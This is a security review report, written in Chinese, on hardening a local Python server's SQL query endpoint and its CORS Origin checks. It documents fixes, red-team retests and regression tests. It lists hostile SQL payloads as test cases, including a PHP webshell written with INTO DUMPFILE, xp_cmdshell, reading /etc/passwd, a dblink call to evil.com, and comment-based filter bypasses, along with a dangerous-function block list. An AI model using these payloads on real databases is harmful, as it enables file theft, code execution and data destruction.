# 后端安全评审与加固（2026-12-22）

> 状态：已完成（两处高危已修，均有回归断言 + 实机验证）
> 范围：`server/server.py`（可选本地数据增强服务，14 个 `/api/*` 端点）
> 相关：`README.md` §八「安全边界」、`test/server.assert.py`（28 条）

## 1. 威胁模型：为什么「只监听 127.0.0.1」不等于安全

服务绑定回环地址，看起来只有本机能访问。但实际有两个攻击者位置：

1. **本机任意进程** —— 无 Origin 头即可调用（这是设计允许的，CLI/测试脚本要用）；
2. **用户浏览器里打开的任意网页** —— 网页可以向 `http://127.0.0.1:PORT` 发请求。
   浏览器**会**发出这种请求；能不能读到响应取决于 CORS，而能不能**造成副作用**只取决于服务端是否放行。

第 2 条是关键：一个用户随手打开的恶意网页，就能驱动他本机的这个服务。

## 2. 发现一：数据库网关执行**任意 SQL**（高危，已修）

`/api/db/query` 把请求里的 `sql` 字段交给 `_db_norm_sql()` 处理后直接执行。
原实现**只检查语句的首个单词**：

```python
first = t.split()[0].lower()
if first in ("select", "show", "with", "describe", "desc", "pragma",
             "explain", "values", "table") or "(" in first:
    return t          # ← 原样放行
return "SELECT * FROM " + t
```

首词在白名单里就**原样放行**。实测（直接调用该函数，非推断）下列输入全部通过：

| 输入 | 后果 |
| --- | --- |
| `SELECT 1 INTO OUTFILE '/tmp/pwned.txt'` | MySQL **任意文件写** |
| `SELECT '<?php system($_GET[c]);?>' INTO DUMPFILE '/var/www/s.php'` | 直接落 **webshell** |
| `WITH x AS (SELECT 1) DELETE FROM users` | PostgreSQL 借 CTE **删数据** |
| `WITH x AS (SELECT 1) UPDATE users SET role=1` | PostgreSQL 借 CTE **改数据** |
| `SELECT 1; DROP TABLE users` | **语句堆叠**（是否生效视驱动而定） |
| `PRAGMA journal_mode=DELETE` | SQLite **写操作** |
| `SELECT 1; ATTACH '/tmp/x' AS x` | SQLite **挂载/创建外部库文件** |

`select` / `with` / `pragma` 都在白名单里，所以这些语句一个都拦不住。

### 修复：`_db_assert_readonly()`

该端点定位是**查询工具**，因此强制只读：

1. **语句堆叠** —— 去掉末尾分号后，中间仍有分号且后面还有内容 → 拒绝；
2. **`INTO OUTFILE` / `INTO DUMPFILE`** → 拒绝；
3. **`PRAGMA`** 只放行只读子集（`table_info` / `index_list` / `database_list` 等）；
4. **写关键字**（`insert|update|delete|drop|create|alter|truncate|replace|merge|grant|revoke|rename|attach|detach|vacuum|reindex|copy|call|exec|execute`）→ 拒绝。

**关键实现细节**：扫描前先用 `_SQL_LITERAL_RE` 把**字符串字面量与引号标识符替换成空格**，
否则会产生假阳性 —— `SELECT update_time FROM logs`（`\b` 词边界不切 `update_time`，因为 `_` 属 `\w`）、
`WHERE note = 'please delete me'`、``SELECT `update` FROM `delete_log` `` 都必须正常放行。

实测：**9 条恶意输入全部拒绝，8 条正常查询全部放行、零假阳性** ✓

## 3. 发现二：`Origin: null` 被无条件放行（高危，已修）

```python
org = self.headers.get("Origin")
if not org or org == "null":
    return True                      # ← 无条件放行
```

浏览器对 **`sandbox` iframe、`file://`、`data:`** 页面都发送 `Origin: null`。
更糟的是 `_cors()` 会把它**回显**成 `Access-Control-Allow-Origin: null`。

实测（起真实服务 + 发请求）：

| Origin | HTTP | ACAO | 含义 |
| --- | --- | --- | --- |
| `null` | **200** | **`null`** | ⚠️ **放行且响应可被跨站读取** |
| `http://evil.com` | 403 | 无 | ✓ 拦住 |
| `http://127.0.0.1.evil.com` | 403 | 无 | ✓ 正则锚定正确，无子串绕过 |
| （无 Origin） | 200 | `*` | 本机 CLI，设计如此 |

组合起来的攻击链：**恶意网页开一个 `sandbox` iframe → iframe 里 fetch 本机 `/api/db/query`
→ 服务端看到 `Origin: null` 放行 → 响应带 `ACAO: null` → iframe 里的 JS 能读回结果**。
再叠加发现一，就是「任意网页可在用户本机执行任意 SQL 并读回数据 / 写文件」。

### 修复：默认拒绝 + 显式开关（用户决定的取舍）

难点在于**本项目支持 `file://` 直接打开 `index.html`**（脚本按普通 script 顺序加载组织，
不是 ES Module），一刀切禁掉会让 file:// 用户的数据增强功能失效。按用户选择采用
**安全默认 + 显式 opt-in**：

- 默认**拒绝** `Origin: null`；
- 新增 `--allow-null-origin` 开关，开启时记 WARNING；
- 被拒绝时返回**可操作提示**（含 `hint` 字段），而不是笼统的「校验未通过」；
- 开关**不放宽外部 Origin**：`http://evil.com` 仍一律 403 ✓。

### 3b. 实测推翻了我的一个假设：file:// 发的**不是** `Origin: null`

上面这版修复的立论是「file:// 用户需要 `--allow-null-origin`」。**用真实 Chrome 实测后，
这个假设是错的**：以 `file://` 打开探针页发起 fetch，服务端日志显示

```
[WARNING] 已拒绝跨站请求：Origin=file:// 路径=/api/stats
```

即 Chrome 137 对 file:// 页面发送的是**字符串 `file://`**，不是 `null`。
用真实 file:// 页面对三种启动方式各测一次：

| 启动方式 | file:// 页面能否调用 |
| --- | --- |
| 默认 | ✗ `Failed to fetch`（403 且不回 ACAO → JS 读不到响应体） |
| `--allow-file-origin` | ✓ **HTTP 200，响应体可读** |
| `--allow-null-origin` | ✗ `Failed to fetch` —— **帮不上 file://** |

由此得到三个结论：

1. **旧实现放行 `null` 对 file:// 毫无帮助** —— file:// 发的 `file://` 本来就不匹配回环正则、
   一律 403。也就是说那次放行**没换来任何可用性**，只是白开了 sandbox iframe 那个洞。
   → 改为默认拒绝**没有任何回归代价** ✓
2. file:// 场景在旧实现下**本来就是坏的**，不是我这次改坏的 ✓
3. 我第一版写进 README 的「file:// 请加 `--allow-null-origin`」是**错误指引**，已订正 ✓

### 3c. 补上正确的开关：`--allow-file-origin`

`file://` 比 `null` **安全得多**：远端网页无法让浏览器发出 `Origin: file://`
（跨协议导航与 file:// iframe 都被浏览器拦），要伪造它得先在用户本机落地一个 HTML
文件并让其被打开。因此给它一个**独立**开关，默认仍拒绝：

| 开关 | 放行的 Origin | 何时需要 | 风险 |
| --- | --- | --- | --- |
| `--allow-file-origin` | `file://` | 用 file:// 直接打开界面 | 较低（需本机落地 HTML） |
| `--allow-null-origin` | `null` | sandbox iframe / `data:` 页面 | **较高**（任意网页可伪造） |

两个开关**互相独立**（开一个不会顺带放行另一个），且都不放宽外部 Origin ✓。
被拒绝时响应体带对应 `hint`（`--allow-file-origin` 或 `--allow-null-origin`），
让用户知道该加哪个开关 —— 否则只会看到「功能坏了」。

实测判定：默认拒绝 null、默认不回显 ACAO、null 开关放行 null、null 开关回显 ACAO、
默认拒绝 file://、file 开关放行 file:// 并回显 ACAO、两开关互不串、两开关都不放宽 evil.com、无 Origin 的本机 CLI 不受影响 —— **全部符合预期** ✓

## 4. 顺带订正的文档漂移

README 写「接口共 8 个」，按代码实测是 **14 个**（漏了 `/api/csv/summary`、`/api/logs`、
`/api/db/types`、`/api/db/test`、`/api/db/tables`、`/api/db/query`）。已订正 ✓

## 4b. 红队复测：初版守卫被绕过 10/15 条（已加固）

第一版只读守卫上线后我**对自己的实现做了红队测试**，结果很不体面：
**15 条绕过手法里 10 条原样放行**。根因是它只做「首词白名单 + 少量写关键字」，
而真正危险的语句**都以白名单首词开头**：

| 绕过手法 | 后果 |
| --- | --- |
| `SELECT load_extension('/tmp/evil.so')` | SQLite 加载 .so → **任意代码执行** |
| `SELECT xp_cmdshell('whoami')` | MSSQL **命令执行** |
| `SELECT lo_export(1234, '/tmp/x')` / `pg_write_file(...)` | PostgreSQL **任意文件写** |
| `SELECT lo_import('/etc/passwd')` / `pg_read_file(...)` | PostgreSQL **任意文件读** |
| `SELECT * FROM OPENROWSET(BULK N'/etc/passwd', ...)` | MSSQL **读文件** |
| `SELECT sys_exec('id')` / `load_file(...)` | MySQL UDF 命令执行 / 读文件 |
| `SELECT * FROM dblink('host=evil.com', ...)` | PostgreSQL **外连**（数据外泄 / SSRF） |
| `SELECT 1 /**/ INTO /**/ OUTFILE '/tmp/x'` | **注释打穿** `\binto\s+outfile\b` 的 `\s+` |

### 加固一：剥注释 + 危险函数黑名单

- **扫描前先剥注释**（`/*…*/`、`--…`、`#…`）：换成一个**空格**而非空串，
  否则会把两侧的词粘成新标识符。MySQL 条件注释 `/*!…*/` 里的内容**会被执行**，
  所以只脱标记、保留内容 ✓。
  这同时修掉一个**假阳性**：`SELECT * FROM t; -- done` 此前被堆叠检查误拒 ✓。
- **危险函数黑名单**（27 个）：`load_extension`/`lo_import`/`lo_export`/`pg_read_file`/
  `pg_write_file`/`pg_ls_dir`/`xp_cmdshell`/`openrowset`/`openquery`/`sys_exec`/`dblink`/
  `writefile`/`readfile`/`load_file`/`utl_file`/`utl_http`/`dbms_java`/`sp_oacreate` 等。
- 复测：**15 条绕过 → 全部拒绝；10 条正常查询 → 全部放行、零误伤** ✓
  （含 `SELECT update_time FROM logs`、``SELECT `update` FROM `delete_log` ``、
  `SELECT lo_import_count FROM t` —— `\b` 词边界 + 先剥离字面量与引号标识符，不会误伤子串）。

> 有一条我一开始误判为「仍绕过」：`SELECT 1 /* ; DROP TABLE users */ FROM t`。
> 实际上 DROP 在**块注释内**，数据库同样当注释处理、永不执行 —— 是我的测试用例标错了，不是缺陷。

### 加固二：连接层只读（真正的兜底）

**黑名单永远不可能完备**（各方言、扩展、UDF 层出不穷），所以第二层防线放在驱动：

- `sqlite` → `file:<abs>?mode=ro` + `uri=True`（路径里的 `?`/`#` 用 `pathname2url` 转义）；
- `duckdb` → `connect(path, read_only=True)`（老版本无此参数则回退）；
- `postgresql`（psycopg2）→ `conn.set_session(readonly=True)`；
- `mysql` → `SET SESSION TRANSACTION READ ONLY`；`oracle`/`dameng` → `SET TRANSACTION READ ONLY`；
- `:memory:` 无落盘数据可保护且不支持 `mode=ro`，保持原样 ✓。

**真库端到端实测**（本机只有 stdlib `sqlite3` 可用，因此这条是**真验证**而非推断）：

| 步骤 | 结果 |
| --- | --- |
| 经守卫送 INSERT/DELETE/DROP/load_extension | ✓ 守卫全部拒绝 |
| **绕过守卫**直接把写语句送 `_db_sql_exec` | ✓ 驱动拒绝：`attempt to write a readonly database` |
| 正常 `SELECT id,name FROM users` | ✓ 返回 `[[1,alice],[2,bob]]` |
| 事后检查磁盘上的库 | ✓ 数据与表结构**均未改动**（表仍只有 `users`） |

会话级只读为 **best-effort**：失败时记 WARNING 并继续（此时仍有关键字守卫作第一层），
不因为「设不上只读」就把正常查询全堵死。

## 5. 验证

`test/server.assert.py`：18 → **40 条**（新增 22 条，已进 CI）

- 写操作 SQL 全部被拒（9 条恶意输入）；
- 只读 SQL 全部放行、无假阳性（8 条正常查询）；
- 只读守卫函数存在；
- `_db_norm_sql` 的**两条返回路径都过了守卫**（防将来重构时被摘掉）；
- 默认拒绝 `Origin: null` + 不回显 ACAO；
- `--allow-null-origin` 时放行 + 回显 `null`；
- 开关不放宽外部 Origin；开关不影响无 Origin 的本机 CLI。

完整 `bash test/ci.sh` 全部通过 ✓

## 6. 仍未解决（诚实清单）

- **无 Origin 的请求一律放行**：这是设计取舍（CLI / 测试脚本需要），但意味着
  **本机任意进程**都能调用全部端点。若要收紧，需要引入启动时生成的一次性令牌
  （写入本地文件、前端读取后随请求带上）—— 改动面较大，本轮未做 ⚠️。
- **关键字守卫仍不完备**（这是原理性的，不是遗漏）：黑名单覆盖不了所有方言/扩展/UDF。
  注释语法（`/* */`、`--`、`#`、MySQL 条件注释 `/*! */`）已处理 ✓，但新的危险函数仍可能漏网 ⚠️。
  **兜底已下沉到连接层只读**，所以即使文本检查被绕过，驱动仍会拒绝写入（sqlite 已真库验证 ✓）。
  更彻底的做法是使用**只读数据库账号** —— 那属于部署侧配置，建议在文档里作为推荐做法。
- **「file:// 发的是 `Origin: file://`」只在 Chrome 137 实测**：Firefox / Safari 是否一致未验证 ⚠️；
  但由于默认策略是「两个都拒绝」，不一致也只会让 file:// 用户多加一个开关，不会引入安全漏洞 ✓。
- **只有 sqlite 的只读连接经过真库验证**：本机仅装了 stdlib `sqlite3`，
  其余方言（MySQL/PG/MSSQL/Oracle/达梦/ClickHouse）既无驱动也无实例，
  其「会话级只读」语句取自各数据库文档，**未在真实实例上验证** ⚠️。
  同理「`INTO OUTFILE` 真能写文件」是**基于语义的推断**；实测证明的是
  「这类语句此前会被原样放行、现在会被拒绝」✓。
- **前端评审未完成**：`frontend-review` 两次委派因 provider 超时失败、零产出，
  已改用云端模型重派，结果待回收。
